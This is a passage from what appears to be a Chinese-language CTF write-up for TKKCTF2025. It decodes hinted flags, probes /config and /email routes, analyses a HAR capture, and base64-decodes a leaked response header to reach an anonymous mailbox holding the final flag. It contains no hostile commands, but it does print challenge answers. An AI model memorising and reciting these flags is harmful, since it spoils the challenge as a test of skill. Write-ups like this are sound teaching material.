![TKKCTF2025-5](./images/05.webp)

解密得到 `xujc{H3ad3rs_Ar3_Th3_K3y_T0_Th3_D4rkw3b_bvt_r3al_1n_C0nfig}`

这还不是最终的 flag，而是一个提示，`headers are the key to the darkweb but real in config`

根据提示给路由 `/config` 发包

text

```
120583e28300b1e2a014a5f416f73476b720023781c66781c2679026f665d6b72107f39285a7807264f44446d476b4c38147a2d7278284d1c5e4d
```

![TKKCTF2025-6](./images/06.webp)

用同样的方法解密得到 `xujc{H3ad3rs_Ar3_Th3_K3y_T0_Th3_D4rkw3b_bvt_r3al_1n_3M41l}`

还是一个提示，`headers are the key to the darkweb but real in email`

根据提示给路由 `/email` 发包，但是没有响应，可以另存为 HAR 使用工具进一步分析

![TKKCTF2025-7](./images/07.webp)

我这里使用的是 [PureWaterSun/har-analyze](https://github.com/PureWaterSun/har-analyzer)

![TKKCTF2025-8](./images/08.webp)

在 `/config` 的响应头发现 `X-Emergency-Contact` 头部 `dGtrY19zaGFkb3dfb3BzXzg4QHlvcG1haWwuY29t`

bese64 解码得到 `tkkc_shadow_ops_88@yopmail.com`

访问 <https://yopmail.com/> 发现这是一个匿名邮箱，输入上面的邮箱地址即可

![TKKCTF2025-9](./images/09.webp)

### FLAG

flag

```
🚩xujc{R3sp0ns3_H3ad3rs_L3ak_Th3_Tru7h}
```
